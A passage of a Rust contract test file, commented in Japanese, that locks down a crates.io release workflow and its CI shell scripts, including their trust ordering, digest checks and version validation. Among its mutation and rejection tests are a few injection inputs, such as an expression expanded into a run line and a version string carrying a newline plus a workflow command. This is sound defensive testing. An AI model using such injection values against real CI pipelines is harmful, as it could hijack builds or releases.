#   cargo-version   「guard: Cargo.toml バージョン一致の検証」。`cargo pkgid` の版と入力の完全一致。
#   published       「guard: crates.io 既公開バージョンの検証」。sparse index に当該版が無いこと。
#   list            「verify: cargo package --list」。公開に含まれるファイル一覧を Step Summary へ書く。
#   dry-run         「verify: cargo publish --dry-run」。パッケージ検証ビルドまでを行う。
# dry-run は依存の build.rs・proc-macro を実行する（ビルドコードを動かす唯一のサブコマンド）ため、
# verify ジョブの最後のステップに置き、後ろに tools/ci のスクリプトを呼ぶステップを置かない
# （ビルドコードは checkout ごとスクリプトを書き換え得る。契約テストが順序を固定する）。
# published の 2 本目の検査（イシュー #3959）は、2xx の本文に対象クレートの版レコード（行頭が
# `{"name":"<RELEASE_CRATE>","vers":"` の行。sparse index の各行はこの順で始まる）が 1 行以上あることを
# `grep -E` で確かめる。`RELEASE_CRATE` は release.yml の `type: choice` の固定の選択肢（英小文字とハイフンだけ）
# なので正規表現のメタ文字を含まず、そのまま埋め込んでよい。この前提が崩れる（選択肢へ `.` などを足す）場合は、
# 固定文字列の行頭判定へ改めること。版の行が途中で切れた本文の検知は対象外。
# sparse index の URL の計算は publish の事後照合（release-publish.sh）と同一で、契約テストが同一性を確かめる。
#
# 前提: 作業ディレクトリはリポジトリルート（承認 SHA の checkout 直下）。本ファイルは `ref: github.sha`
# （`expected_sha` 検証済み）の checkout の一部で、信頼の範囲は同じコミットの release.yml と同じ。
# 本文の全体は workflow_release_expected_sha_contract.rs が固定する。

"###,
    ),
];

/// 生の release.yml の `run:` 行（コメントを除く）の全件。
fn raw_run_lines(raw: &str) -> Vec<String> {
    raw.lines()
        .filter(|l| l.trim_start().starts_with("run:"))
        .map(str::to_string)
        .collect()
}

/// `run:` が固定の 1 行であること。`run: |` は承認 SHA の検証ステップの 4 件だけで、`${{` を含む `run` は無い
/// （入力を式で `run` へ展開しない）。
fn check_raw_runs(raw: &str) -> Result<(), String> {
    let got = raw_run_lines(raw);
    if got.iter().map(String::as_str).ne(EXPECTED_RAW_RUN_LINES) {
        return Err(format!(
            "`run:` の行が固定の並び（承認 SHA の検証以外は `bash tools/ci/<name>.sh [固定の引数]` の 1 行）と一致しない: {got:#?}"
        ));
    }
    if got.iter().any(|l| l.contains("${{")) {
        return Err("`run:` の行に `${{` がある".into());
    }
    // `run: |` はすべて承認 SHA の検証ステップに属する。
    let mut multi = 0;
    for job in JOB_ORDER {
        for step in split_steps(&job_text(raw, job)?)? {
            if step.lines().any(|l| l == "        run: |") {
                let name = step_keys(&step)
                    .into_iter()
                    .find(|(k, _)| k == "name")
                    .map(|(_, v)| v)
                    .unwrap_or_default();
                if name != format!("\"{GUARD_STEP_NAME}\"") {
                    return Err(format!(
                        "{job} の `run: |`（複数行）が承認 SHA の検証ステップ以外にある: {name}"
                    ));
                }
                multi += 1;
            }
        }
    }
    if multi != 4 {
        return Err(format!(
            "`run: |` の複数行ステップが承認 SHA の検証の 4 件でない（{multi} 件）"
        ));
    }
    Ok(())
}

/// 生の release.yml のスクリプト呼び出し `(スクリプト名, 引数)` を出現順に返す（設定の検査を除く）。
fn raw_script_calls(raw: &str) -> Vec<(String, Option<String>)> {
    raw.lines()
        .filter_map(release_scripts::parse_run_line)
        .filter(|(n, _)| n != "release-config-guard.sh")
        .collect()
}

/// 各スクリプトの形（`release_scripts::parse_script`）と、呼び出しとの対応を検査する。
/// 複数サブコマンドのスクリプトは、サブコマンドの全件がちょうど 1 回ずつ呼ばれる。補助関数は、呼び出されるいずれかの
/// サブコマンドから使われる。単一目的のスクリプトは引数なしで呼ばれる。未使用のコードを本文に残さない。
fn check_scripts_used(raw: &str, script: &dyn Fn(&str) -> String) -> Result<(), String> {
    let calls = raw_script_calls(raw);
    for name in NEW_SCRIPTS {
        let text = script(name);
        let header = SCRIPT_HEADERS
            .iter()
            .find(|(n, _)| *n == name)
            .map(|(_, h)| *h)
            .ok_or(format!("{name} の前置きの固定内容が無い"))?;
        if !text.starts_with(header)
            || !text[header.len()..].starts_with(release_scripts::ROOT_CHECK)
        {
            return Err(format!(
                "{name} の前置き（冒頭のコメント）が固定内容と一致しない"
            ));
        }
        let parsed = release_scripts::parse_script(&text).map_err(|e| format!("{name}: {e}"))?;
        let mine: Vec<&Option<String>> = calls
            .iter()
            .filter(|(n, _)| n == name)
            .map(|(_, a)| a)
            .collect();
        if mine.is_empty() {
            return Err(format!("{name} が release.yml から呼ばれていない"));
        }
        if parsed.subs.is_empty() {
            if mine.iter().any(|a| a.is_some()) {
                return Err(format!("{name} は引数なしで呼ばれる必要がある"));
            }
            continue;
        }
        let mut called: Vec<String> = mine.iter().filter_map(|a| (*a).clone()).collect();
        called.sort();
        let mut want = parsed.subs.clone();
        want.sort();
        if called != want {
            return Err(format!(
                "{name} のサブコマンドとその呼び出しが 1 対 1 でない: 呼び出し {called:?} / 定義 {want:?}"
            ));
        }
        let mut used_helpers: Vec<String> = Vec::new();
        for sub in &parsed.subs {
            let body = release_scripts::expand_run(&script(name), Some(sub))?;
            for l in body {
                if let Some(h) = l.strip_suffix("() {") {
                    if !used_helpers.iter().any(|u| u == h) {
                        used_helpers.push(h.to_string());
                    }
                }
            }
        }
        for (f, _) in parsed.funcs.iter().filter(|(f, _)| !f.starts_with("cmd_")) {
            if !used_helpers.contains(f) {
                return Err(format!(
                    "{name} の補助関数 `{f}` がどのサブコマンドからも使われない"
                ));
            }
        }
    }
    Ok(())
}

/// ビルドコード（依存の build.rs・proc-macro）を実行するステップより後に、`tools/ci` のスクリプトを呼ぶステップが
/// 無いこと（信頼の不変条件）。ビルドコードは同じユーザーで動き、checkout ごとスクリプトを書き換え得るため、
/// 書き換え後のスクリプトを後続のステップが実行する経路を断つ。ビルドコードを実行するステップは、展開済みの本文の
/// cargo の行で判定する（ステップ名・スクリプト名には頼らない）。package と publish にはそのステップが無い。
fn check_no_script_after_build_code(raw: &str, expanded: &str) -> Result<(), String> {
    for job in JOB_ORDER {
        let raw_steps = split_steps(&job_text(raw, job)?)?;
        let exp_steps = split_steps(&job_text(expanded, job)?)?;
        if raw_steps.len() != exp_steps.len() {
            return Err(format!("{job} のステップ数が展開の前後で違う"));
        }
        // publish の `cargo publish` は `--no-verify`（検証ビルドをしない）で、許可リストの行は非ビルドとみなす。
        let building: Vec<usize> = (0..exp_steps.len())
            .filter(|&i| {
                cargo_lines(&exp_steps[i]).iter().any(|t| {
                    !NON_BUILDING_CARGO_LINES.contains(&t.as_str())
                        && !(job == "publish" && PUBLISH_CARGO_PUBLISH_LINES.contains(&t.as_str()))
                })
            })
            .collect();
        match (job, building.as_slice()) {
            ("package" | "publish", []) => {}
            ("package" | "publish", _) => {
                return Err(format!("{job} にビルドコードを実行するステップがある"));
            }
            ("build" | "verify", [b]) => {
                if let Some(i) =
                    (b + 1..raw_steps.len()).find(|&i| raw_steps[i].contains("tools/ci/"))
                {
                    return Err(format!(
                        "{job} のビルドコードを実行するステップより後に、tools/ci のスクリプトを呼ぶステップがある（{} 番目）",
                        i + 1
                    ));
                }
                if b + 1 != raw_steps.len() {
                    return Err(format!(
                        "{job} のビルドコードを実行するステップが最後のステップでない"
                    ));
                }
            }
            _ => {
                return Err(format!(
                    "{job} でビルドコードを実行するステップがちょうど 1 つでない（{building:?}）"
                ));
            }
        }
    }
    Ok(())
}

/// 生の release.yml とスクリプトの実体（`script`）の全体を検査する（固定の 1 行・スクリプトの形・展開後の既存の検査・
/// 信頼の不変条件）。
fn check_scripted(raw: &str, script: &dyn Fn(&str) -> String) -> Result<(), String> {
    check_raw_runs(raw)?;
    check_scripts_used(raw, script)?;
    let expanded = release_scripts::expand_workflow(raw, script)?;
    check_all(&expanded)?;
    check_no_script_after_build_code(raw, &expanded)
}

#[test]
fn release_scripts_satisfy_contract_for_real_files() {
    check_scripted(&read_raw_release_workflow(), &|n| {
        release_scripts::read_script(n)
    })
    .unwrap_or_else(|e| panic!("{e}"));
}

/// 実ファイルの release.yml に、スクリプト `name` の本文を `f` で変えたものを使った変異を検査して理由を返す。
fn scripted_err_with_script(name: &str, f: impl Fn(&str) -> String) -> String {
    let raw = read_raw_release_workflow();
    check_scripted(&raw, &|n| {
        let t = release_scripts::read_script(n);
        if n == name {
            f(&t)
        } else {
            t
        }
    })
    .expect_err("変異が拒否されなかった")
}

fn scripted_err_with_raw(f: impl Fn(&str) -> String) -> String {
    check_scripted(&f(&read_raw_release_workflow()), &|n| {
        release_scripts::read_script(n)
    })
    .expect_err("変異が拒否されなかった")
}

#[test]
fn mutation_raw_run_lines_are_rejected_with_reason() {
    let reason = "`run:` の行が固定の並び";
    let verify_line = "        run: bash tools/ci/release-verify.sh published";
    for (label, from, to) in [
        (
            "引数の変更",
            verify_line,
            "        run: bash tools/ci/release-verify.sh published extra",
        ),
        (
            "コマンドの連結",
            verify_line,
            "        run: bash tools/ci/release-verify.sh published && true",
        ),
        (
            "別のスクリプト",
            verify_line,
            "        run: bash tools/ci/release-publish.sh",
        ),
        (
            "bash 以外",
            verify_line,
            "        run: sh tools/ci/release-verify.sh published",
        ),
        (
            "引数なし",
            "        run: bash tools/ci/release-verify.sh list",
            "        run: bash tools/ci/release-verify.sh",
        ),
        (
            "設定の検査の置換",
            "        run: bash tools/ci/release-config-guard.sh",
            "        run: bash tools/ci/release-rustup-setup.sh",
        ),
    ] {
        let e = scripted_err_with_raw(|s| s.replacen(from, to, 1));
        assert!(e.contains(reason), "{label}: {e}");
    }
    // 入力を式で `run` へ展開する。
    let e = scripted_err_with_raw(|s| {
        s.replacen(
            verify_line,
            "        run: bash tools/ci/release-verify.sh published ${{ inputs.version }}",
            1,
        )
    });
    assert!(e.contains(reason), "式の展開: {e}");
    // 検証ステップを `run: |` の複数行へ戻す（独自ロジックの YAML への書き戻し）。
    let e = scripted_err_with_raw(|s| {
        s.replacen(
            verify_line,
            "        run: |\n          set -euo pipefail\n          echo x",
            1,
        )
    });
    assert!(e.contains(reason), "複数行への書き戻し: {e}");
    // 余分な `run` のステップの追加。
    let e = scripted_err_with_raw(|s| {
        s.replacen(
            "      - name: \"verify: cargo package --list\"\n",
            "      - name: extra\n        run: echo hi\n\n      - name: \"verify: cargo package --list\"\n",
            1,
        )
    });
    assert!(e.contains(reason), "余分な run: {e}");
}

#[test]
fn mutation_run_block_outside_the_sha_guard_step_is_rejected_with_reason() {
    // `run: |` の件数と並びが同じでも、承認 SHA の検証ステップ以外にある複数行は拒否する
    // （並びの固定とは別の、帰属の検査）。
    let raw = read_raw_release_workflow();
    let guard_head = "      - name: \"guard: 承認 SHA（expected_sha）の検証\"\n";
    let renamed = raw.replacen(guard_head, "      - name: \"guard: other\"\n", 1);
    let e = check_raw_runs(&renamed).expect_err("改名");
    assert!(e.contains("承認 SHA の検証ステップ以外にある"), "{e}");
}

#[test]
fn mutation_script_shape_changes_are_rejected_with_reason() {
    for (label, name, f, reason) in [
        (
            "本文のコメント行",
            "release-publish.sh",
            (|t: &str| {
                t.replacen(
                    "\nunset CARGO_REGISTRY_TOKEN\n",
                    "\n# note\nunset CARGO_REGISTRY_TOKEN\n",
                    1,
                )
            }) as fn(&str) -> String,
            "本文にコメント行がある",
        ),
        (
            "前置き（ルート確認）の削除",
            "release-verify.sh",
            |t: &str| {
                t.replacen(
                    "if [ ! -f Cargo.toml ] || [ ! -d crates ]; then",
                    "if false; then",
                    1,
                )
            },
            "固定の前置き",
        ),
        (
            "shebang の変更",
            "release-verify.sh",
            |t: &str| t.replacen("#!/usr/bin/env bash", "#!/bin/sh", 1),
            "1 行目が",
        ),
        (
            "CR の混入",
            "release-rustup-setup.sh",
            |t: &str| t.replace('\n', "\r\n"),
            "CR がある",
        ),
        (
            "ディスパッチャの既定の分岐の削除",
            "release-verify.sh",
            |t: &str| {
                t.replacen(
                    "  *)\n    echo \"::error::unknown subcommand.\"\n    exit 1\n    ;;\n",
                    "",
                    1,
                )
            },
            "ディスパッチャが固定の形",
        ),
        (
            "未使用の補助関数の追加",
            "release-package-digest.sh",
            |t: &str| {
                t.replacen(
                    "cmd_emit() {",
                    "unused_helper() {\n  true\n}\ncmd_emit() {",
                    1,
                )
            },
            "どのサブコマンドからも使われない",
        ),
        (
            "ディスパッチャにないサブコマンド",
            "release-verify.sh",
            |t: &str| {
                t.replacen(
                    "case \"${1:-}\" in",
                    "cmd_extra() {\n  true\n}\ncase \"${1:-}\" in",
                    1,
                )
            },
            "`cmd_` 関数の並び",
        ),
        (
            "関数の字下げの崩れ",
            "release-package-digest.sh",
            |t: &str| t.replacen("  package_crate\n  echo", "package_crate\n  echo", 1),
            "字下げが 2 でない",
        ),
    ] {
        // 形の検査（`parse_script`）の理由は、そのまま確かめる。前置きの全文固定は、これらの変異を先に拒否する
        // （`check_scripted` の理由は前置きの不一致になる）ため、両方を確かめる。
        let mutated = f(&release_scripts::read_script(name));
        let e = release_scripts::parse_script(&mutated)
            .map(|_| String::new())
            .unwrap_or_else(|e| e);
        let e2 = scripted_err_with_script(name, f);
        assert!(
            e.contains(reason) || (e.is_empty() && e2.contains(reason)),
            "{label}: {e} / {e2}"
        );
        if e.is_empty() {
            continue;
        }
        assert!(
            e2.contains(reason) || e2.contains("前置き（冒頭のコメント）が固定内容と一致しない"),
            "{label}: {e2}"
        );
    }
}

#[test]
fn mutation_script_header_changes_are_rejected_with_reason() {
    // 前置き（役割・呼び出し元・前提の説明）も全文固定。1 文字の変更・行の追加・削除を拒否する。
    for name in NEW_SCRIPTS {
        for (label, f) in [
            (
                "文言の変更",
                (|t: &str| t.replacen("release.yml", "release.yaml", 1)) as fn(&str) -> String,
            ),
            ("行の追加", |t: &str| {
                t.replacen("\n#\n", "\n#\n# extra\n", 1)
            }),
            ("コメント行の削除", |t: &str| {
                t.replacen("\n#\n", "\n", 1)
            }),
        ] {
            let e = scripted_err_with_script(name, f);
            assert!(
                e.contains("前置き（冒頭のコメント）が固定内容と一致しない"),
                "{name} {label}: {e}"
            );
        }
    }
}

#[test]
fn mutation_script_body_changes_are_rejected_with_reason() {
    // スクリプトの本文を変えると、展開後のステップ全文の固定と個別の検査が、理由つきで拒否する。
    for (label, name, from, to, reason) in [
        (
            "cargo publish に --no-verify が無い",
            "release-publish.sh",
            " --locked --no-verify; then",
            " --locked; then",
            "`cargo publish` を含む行が所定の行",
        ),
        (
            "トークンの unset の削除",
            "release-publish.sh",
            "unset CARGO_REGISTRY_TOKEN\n",
            "true\n",
            "`CARGO_REGISTRY_TOKEN` の綴りが env の 1 行と `unset` の 1 行の 2 回だけでない",
        ),
        (
            "ダイジェストの比較の無効化",
            "release-package-digest.sh",
            "if [ \"${crate_sha256}\" != \"${EXPECTED_CRATE_SHA256}\" ]; then",
            "if false; then",
            "が無い（または順序が違う）",
        ),
        (
            "読み取り専用化の削除",
            "release-package-digest.sh",
            "  chmod -R a-w \"${extract_dir}\"\n",
            "",
            "`chmod -R a-w \"${extract_dir}\"` が無い",
        ),
        (
            "検証ビルドの --locked の削除",
            "release-package-build.sh",
            "cargo build --locked ",
            "cargo build ",
            "許可リスト外の cargo の行",
        ),
        (
            "既公開検査の無効化",
            "release-verify.sh",
            "grep -qF -- ",
            "grep -q -- ",
            "本文が固定内容と一致しない",
        ),
        (
            "rustup の確認の削除",
            "release-rustup-setup.sh",
            "rustup show\n",
            "true\n",
            "本文が固定内容と一致しない",
        ),
    ] {
        let e = scripted_err_with_script(name, |t| {
            assert!(t.contains(from), "{label}: 変異対象が無い");
            t.replacen(from, to, 1)
        });
        assert!(e.contains(reason), "{label}: {e}");
    }
}

#[test]
fn mutation_script_after_build_code_is_rejected_with_reason() {
    // 信頼の不変条件: ビルドコード（verify の dry-run・build の検証ビルド）より後に tools/ci のスクリプトを
    // 呼ぶステップを置かない。置き場所の変異（YAML 側）とビルドコードの混入（スクリプト側）の両方を拒否する。
    let reason_after =
        "ビルドコードを実行するステップより後に、tools/ci のスクリプトを呼ぶステップがある";
    let raw = read_raw_release_workflow();
    let real = |n: &str| release_scripts::read_script(n);
    // (a) verify の dry-run の後ろへ設定の検査を足す。
    let dry = "        run: bash tools/ci/release-verify.sh dry-run\n";
    let m = raw.replacen(
        dry,
        &format!("{dry}\n      - name: late\n        run: bash tools/ci/release-config-guard.sh\n"),
        1,
    );
    let e =
        check_no_script_after_build_code(&m, &release_scripts::expand_workflow(&m, &real).unwrap())
            .expect_err("verify");
    assert!(e.contains(reason_after), "{e}");
    // (b) build の検証ビルドの後ろへ足す。
    let compile = "        run: bash tools/ci/release-package-build.sh\n";
    let m = raw.replacen(
        compile,
        &format!(
            "{compile}\n      - name: late\n        run: bash tools/ci/release-rustup-setup.sh\n"
        ),
        1,
    );
    let e =
        check_no_script_after_build_code(&m, &release_scripts::expand_workflow(&m, &real).unwrap())
            .expect_err("build");
    assert!(e.contains(reason_after), "{e}");
    // (c) verify の `--list` を dry-run の後ろへ移す。
    let list_step = "      - name: \"verify: cargo package --list\"";
    let (a, _) = (raw.find(list_step).unwrap(), 0);
    let end = raw[a..].find("\n\n").unwrap() + a + 2;
    let step = raw[a..end].to_string();
    let without = format!("{}{}", &raw[..a], &raw[end..]);
    let at = without.find(dry).unwrap() + dry.len();
    let moved = format!(
        "{}\n{}{}",
        &without[..at],
        step.trim_end_matches('\n'),
        &without[at..]
    );
    let e = check_no_script_after_build_code(
        &moved,
        &release_scripts::expand_workflow(&moved, &real).unwrap(),
    )
    .expect_err("移動");
    assert!(e.contains(reason_after), "list の移動: {e}");
    assert!(check_scripted(&moved, &real).is_err());
    // (d) スクリプト側: 先行ステップのサブコマンドへビルドコードを混ぜる（verify の `list` に dry-run を足す）。
    let e = scripted_err_with_script("release-verify.sh", |t| {
        t.replacen(
            "cargo package --list -p \"${RELEASE_CRATE}\" --locked\n",
            "cargo publish --dry-run -p \"${RELEASE_CRATE}\" --locked\n    cargo package --list -p \"${RELEASE_CRATE}\" --locked\n",
            1,
        )
    });
    assert!(
        e.contains("verify の cargo の行") && e.contains("ちょうど 1 回でない"),
        "{e}"
    );
    // (e) package の共有関数から --no-verify を外す（package・build・publish のすべてがビルドコードを動かす）。
    let e = scripted_err_with_script("release-package-digest.sh", |t| {
        t.replacen(
            " --locked --no-verify\n  crates=",
            " --locked\n  crates=",
            1,
        )
    });
    assert!(e.contains("許可リスト外の cargo の行を持つ"), "{e}");
}

// ---- スクリプトの実ファイル: git のモード・シンボリックリンク・ルート確認・実行 ----

/// `git ls-files -s -- <rel>` の出力が通常ファイル（モード 100644 / 100755）の 1 件であること。
fn check_script_git_mode(rel: &str, out: &str) -> Result<(), String> {
    let mut lines = out.lines();
    let (Some(line), None) = (lines.next(), lines.next()) else {
        return Err(format!(
            "{rel} が git で追跡された 1 件として見つからない: {out:?}"
        ));
    };
    let (meta, path) = line.split_once('\t').unwrap_or((line, ""));
    let mode = meta.split(' ').next().unwrap_or("");
    if path != rel || !matches!(mode, "100644" | "100755") {
        return Err(format!(
            "{rel} が git 上で通常ファイルではない（モード {mode}）: {line}"
        ));
    }
    Ok(())
}

/// release.yml が呼ぶスクリプト全件（設定の検査 + 新規 5 本）。
fn all_release_scripts() -> Vec<String> {
    let mut v = vec!["release-config-guard.sh".to_string()];
    v.extend(NEW_SCRIPTS.iter().map(|s| s.to_string()));
    v
}

#[test]
fn release_scripts_are_tracked_regular_files_without_symlinks() {
    let root = release_scripts::repo_root();
    for name in all_release_scripts() {
        let rel = format!("tools/ci/{name}");
        let out = std::process::Command::new("git")
            .arg("-C")
            .arg(&root)
            .args(["ls-files", "-s", "--", &rel])
            .output()
            .expect("git を起動できない（スキップせず失敗とする）");
        assert!(out.status.success(), "{rel}: git ls-files が失敗した");
        check_script_git_mode(&rel, &String::from_utf8_lossy(&out.stdout))
            .unwrap_or_else(|e| panic!("{e}"));
        release_scripts::check_no_symlink_components(&root, &rel).unwrap_or_else(|e| panic!("{e}"));
    }
}

#[test]
fn mutation_script_git_mode_is_rejected_with_reason() {
    let rel = "tools/ci/release-verify.sh";
    let ok = format!("100755 0123456789abcdef0123456789abcdef01234567 0\t{rel}\n");
    check_script_git_mode(rel, &ok).unwrap_or_else(|e| panic!("{e}"));
    check_script_git_mode(rel, &ok.replacen("100755", "100644", 1)).unwrap();
    for (label, mutated) in [
        ("シンボリックリンク", ok.replacen("100755", "120000", 1)),
        ("サブモジュール", ok.replacen("100755", "160000", 1)),
        ("未追跡", String::new()),
        ("別パス", ok.replacen("release-verify", "other", 1)),
        ("複数件", format!("{ok}{ok}")),
    ] {
        let e = check_script_git_mode(rel, &mutated).expect_err(label);
        assert!(
            e.contains("見つからない") || e.contains("通常ファイルではない"),
            "{label}: {e}"
        );
    }
}

#[cfg(unix)]
#[test]
fn release_scripts_stop_outside_the_repository_root() {
    // ルート確認（fail-closed）: リポジトリルート以外では、固定文で `exit 1` する（サブコマンドの解釈より前）。
    let root = release_scripts::repo_root();
    let empty = tool_dir_fixture(&[]);
    for name in all_release_scripts() {
        let out = std::process::Command::new("bash")
            .arg(root.join("tools/ci").join(&name))
            .current_dir(&empty.0)
            .env_clear()
            .env("PATH", std::env::var("PATH").unwrap_or_default())
            .output()
            .expect("bash を起動できない");
        let text = String::from_utf8_lossy(&out.stdout);
        assert_eq!(out.status.code(), Some(1), "{name}: {text}");
        assert!(
            text.contains("run this script from the repository root"),
            "{name}: {text}"
        );
    }
}

/// 実行テストの後で、読み取り専用にされた展開先を消せるように書き込み権限を戻す Drop ガード
/// （`ToolDirFixture` より後に宣言し、先に drop されるようにする）。
#[cfg(unix)]
struct RestoreWrite(std::path::PathBuf);

#[cfg(unix)]
impl Drop for RestoreWrite {
    fn drop(&mut self) {
        let _ = std::process::Command::new("chmod")
            .arg("-R")
            .arg("u+w")
            .arg(&self.0)
            .status();
    }
}

/// `release-package-digest.sh` の実ファイルを偽 cargo で実行した結果。
#[cfg(unix)]
struct DigestRun {
    code: i32,
    text: String,
    github_output: String,
    crate_sha256: String,
}

/// `release-package-digest.sh` の実行用フィクスチャ（一時ディレクトリは `ToolDirFixture` の Drop ガードで消す。
/// ファイル・ディレクトリは `create_new` / `create_dir`（既存なら消さずに失敗する）で 1 度だけ作る）。
/// 偽 `cargo`（`package -p <crate> --locked --no-verify` だけを解釈）と、`extra_tools` の名前の何もしない
/// 実行可能ファイル（偽の curl・jq・timeout）を `bin/` に置く。
#[cfg(unix)]
struct DigestFixture {
    dir: ToolDirFixture,
}

#[cfg(unix)]
impl DigestFixture {
    fn new(extra_tools: &[&str]) -> Self {
        let dir = tool_dir_fixture(&[]);
        let root = &dir.0;
        for d in ["bin", "runner-temp", "stage"] {
            std::fs::create_dir(root.join(d)).unwrap_or_else(|e| panic!("{d} を作れない: {e}"));
        }
        let stage = root.join("stage");
        std::fs::create_dir(stage.join("fandhe-frontend-core-1.2.3")).expect("ステージング");
        write_new(
            &stage.join("fandhe-frontend-core-1.2.3/Cargo.toml"),
            b"[package]\nname = \"x\"\n",
        );
        let st = std::process::Command::new("tar")
            .arg("-czf")
            .arg(root.join("crate-src"))
            .arg("-C")
            .arg(&stage)
            .arg("fandhe-frontend-core-1.2.3")
            .status()
            .expect("tar を起動できない");
        assert!(st.success());
        let b = bash_path();
        write_executable(
            &root.join("bin/cargo"),
            &format!(
                "#!{}\nset -e\n[ \"$1\" = package ] && [ \"$2\" = -p ] && [ \"$4\" = --locked ] && [ \"$5\" = --no-verify ] || exit 64\nmkdir -p \"${{CARGO_TARGET_DIR}}/package\"\ncase \"${{FAKE_CARGO_MODE}}\" in\n  ok) cp \"${{FAKE_CRATE_SRC}}\" \"${{CARGO_TARGET_DIR}}/package/$3-1.2.3.crate\" ;;\n  two) cp \"${{FAKE_CRATE_SRC}}\" \"${{CARGO_TARGET_DIR}}/package/$3-1.2.3.crate\"; cp \"${{FAKE_CRATE_SRC}}\" \"${{CARGO_TARGET_DIR}}/package/$3-1.2.4.crate\" ;;\n  none) ;;\nesac\n",
                b.display()
            ),
        );
        for t in extra_tools {
            write_executable(&root.join("bin").join(t), "#!/bin/sh\nexit 0\n");
        }
        write_new(&root.join("github-output"), b"");
        DigestFixture { dir }
    }

    fn extract_dir(&self) -> std::path::PathBuf {
        self.dir
            .0
            .join("runner-temp/fandhe-frontend-release-extract")
    }

    /// `release-package-digest.sh <sub>` を、リポジトリルートで偽 cargo を使って実行する。`mode`: `ok`（.crate 1 件）・
    /// `two`（2 件）・`none`（0 件）。`expected` は `EXPECTED_CRATE_SHA256`。
    fn run(&self, sub: &str, mode: &str, expected: Option<&str>) -> DigestRun {
        let root = &self.dir.0;
        let sha = sha256_test_path();
        let path = format!("{}:{}", root.join("bin").display(), sha.path);
        let mut cmd = std::process::Command::new(bash_path());
        cmd.arg(release_scripts::repo_root().join("tools/ci/release-package-digest.sh"))
            .current_dir(release_scripts::repo_root())
            .env_clear()
            .env("PATH", path)
            .env("RELEASE_CRATE", "fandhe-frontend-core")
            .env("CARGO_TARGET_DIR", root.join("target"))
            .env("RUNNER_TEMP", root.join("runner-temp"))
            .env("GITHUB_OUTPUT", root.join("github-output"))
            .env("FAKE_CRATE_SRC", root.join("crate-src"))
            .env("FAKE_CARGO_MODE", mode);
        if !sub.is_empty() {
            cmd.arg(sub);
        }
        if let Some(e) = expected {
            cmd.env("EXPECTED_CRATE_SHA256", e);
        }
        let out = cmd.output().expect("bash を起動できない");
        DigestRun {
            code: out.status.code().unwrap_or(-1),
            text: format!(
                "{}{}",
                String::from_utf8_lossy(&out.stdout),
                String::from_utf8_lossy(&out.stderr)
            ),
            github_output: std::fs::read_to_string(root.join("github-output")).unwrap_or_default(),
            crate_sha256: sha256_of(&root.join("crate-src")),
        }
    }
}

#[cfg(unix)]
#[test]
fn package_digest_script_file_behaves_by_execution() {
    let wrong = "b".repeat(64);
    // emit: 1 件なら sha256 をジョブ出力とログへ書く。0 件・2 件・不明な引数は固定文で止める。
    let f = DigestFixture::new(&[]);
    let r = f.run("emit", "ok", None);
    assert_eq!(r.code, 0, "{}", r.text);
    assert_eq!(
        r.github_output,
        format!("crate_sha256={}\n", r.crate_sha256)
    );
    assert!(
        r.text
            .contains(&format!("release-crate-sha256={}", r.crate_sha256)),
        "{}",
        r.text
    );
    for mode in ["two", "none"] {
        let f = DigestFixture::new(&[]);
        let r = f.run("emit", mode, None);
        assert_eq!(r.code, 1, "{mode}: {}", r.text);
        assert!(
            r.text.contains("expected exactly one packaged .crate file"),
            "{mode}: {}",
            r.text
        );
        assert_eq!(r.github_output, "", "{mode}: 失敗時はジョブ出力へ書かない");
    }
    // 未知のサブコマンド・引数なしは、ルート確認の後の固定文で止める（複数の引数は 1 つの空白入り引数ではなく、
    // 先頭の引数だけがディスパッチャに見える）。
    for sub in ["", "other", "Emit"] {
        let f = DigestFixture::new(&[]);
        let r = f.run(sub, "ok", None);
        assert_eq!(r.code, 1, "{sub:?}: {}", r.text);
        assert!(r.text.contains("unknown subcommand"), "{sub:?}: {}", r.text);
    }
    // extract: 一致なら照合した .crate を展開して読み取り専用にする。
    let f = DigestFixture::new(&[]);
    let _restore = RestoreWrite(f.dir.0.join("runner-temp"));
    let sha = f.run("emit", "ok", None).crate_sha256;
    let r = f.run("extract", "ok", Some(&sha));
    assert_eq!(r.code, 0, "{}", r.text);
    assert!(f
        .extract_dir()
        .join("fandhe-frontend-core-1.2.3/Cargo.toml")
        .is_file());
    assert!(
        std::fs::metadata(f.extract_dir())
            .unwrap()
            .permissions()
            .readonly(),
        "展開先が読み取り専用でない"
    );
    // 展開先が既にある場合は消さずに止める。
    let r = f.run("extract", "ok", Some(&sha));
    assert_eq!(r.code, 1, "{}", r.text);
    assert!(
        r.text.contains("extraction directory already exists"),
        "{}",
        r.text
    );
    // 不一致・期待値の欠落/形式不正は、展開に進まず固定文で止める。
    let f2 = DigestFixture::new(&[]);
    let _restore2 = RestoreWrite(f2.dir.0.join("runner-temp"));
    let r = f2.run("extract", "ok", Some(&wrong));
    assert_eq!(r.code, 1, "{}", r.text);
    assert!(r.text.contains("package digest mismatch"), "{}", r.text);
    assert!(
        r.text.contains(&wrong) && r.text.contains(&r.crate_sha256),
        "{}",
        r.text
    );
    assert!(!f2.extract_dir().exists());
    for bad in ["", "XYZ", "AAAA"] {
        let r = f2.run("extract", "ok", Some(bad));
        assert_eq!(r.code, 1, "{bad:?}: {}", r.text);
        assert!(
            r.text.contains("missing or malformed"),
            "{bad:?}: {}",
            r.text
        );
        assert!(!f2.extract_dir().exists(), "{bad:?}");
    }
    // check: 偽の curl・jq・timeout を PATH に置いたうえで、一致なら成功、不一致なら固定文で止める。
    let f3 = DigestFixture::new(&["curl", "jq", "timeout"]);
    let sha = f3.run("emit", "ok", None).crate_sha256;
    let r = f3.run("check", "ok", Some(&sha));
    assert_eq!(r.code, 0, "{}", r.text);
    assert!(!f3.extract_dir().exists(), "check は展開しない");
    let r = f3.run("check", "ok", Some(&wrong));
    assert_eq!(r.code, 1, "{}", r.text);
    assert!(r.text.contains("package digest mismatch"), "{}", r.text);
}

#[cfg(unix)]
#[test]
fn verify_version_format_script_file_behaves_by_execution() {
    // 実ファイルのスクリプトを `bash <ファイル> version-format` で実行する（正常値は通り、改行・CR 等は固定の 1 行で拒否）。
    let run = |v: &str| {
        std::process::Command::new(bash_path())
            .arg(release_scripts::repo_root().join("tools/ci/release-verify.sh"))
            .arg("version-format")
            .current_dir(release_scripts::repo_root())
            .env_clear()
            .env("PATH", std::env::var("PATH").unwrap_or_default())
            .env("RELEASE_VERSION", v)
            .output()
            .expect("bash を起動できない")
    };
    for ok in ["0.1.1", "1.2.3-rc.1", "1.2.3+build.5"] {
        assert!(run(ok).status.success(), "{ok}");
    }
    for bad in ["0.1.0\n::notice::x", "0.1.0\r", "", "v0.1.0", "0.1"] {
        let out = run(bad);
        assert_eq!(out.status.code(), Some(1), "{bad:?}");
